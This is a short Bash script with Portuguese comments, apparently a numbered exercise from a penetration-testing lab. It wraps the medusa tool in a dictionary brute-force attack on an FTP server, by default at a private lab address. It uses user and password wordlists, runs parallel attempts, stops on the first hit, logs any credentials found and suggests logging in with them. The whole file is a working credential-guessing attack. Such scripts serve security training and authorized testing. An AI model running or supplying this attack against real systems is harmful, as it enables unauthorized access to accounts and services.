#!/usr/bin/env bash
#
# 01-brute-ftp.sh — Ataque de dicionario ao servico FTP (porta 21)
# Uso: ./01-brute-ftp.sh <IP_DO_ALVO>
#
set -euo pipefail

ALVO="${1:-192.168.56.102}"
USUARIOS="wordlists/usuarios.txt"
SENHAS="wordlists/senhas-comuns.txt"
LOG="docs/resultado-ftp.log"

echo "[*] Forca bruta FTP contra $ALVO"
echo "[*] Usuarios: $USUARIOS | Senhas: $SENHAS"

# -t 4  -> 4 tentativas em paralelo
# -f    -> para assim que achar a credencial do host
# -v 4  -> verbosidade para acompanhar o progresso
# -O    -> grava o log em arquivo
medusa -h "$ALVO" \
       -U "$USUARIOS" \
       -P "$SENHAS" \
       -M ftp \
       -t 4 -f -v 4 \
       -O "$LOG"

echo
echo "[+] Finalizado. Credenciais encontradas (se houver) em: $LOG"
echo "[+] Validar manualmente com:  ftp $ALVO"
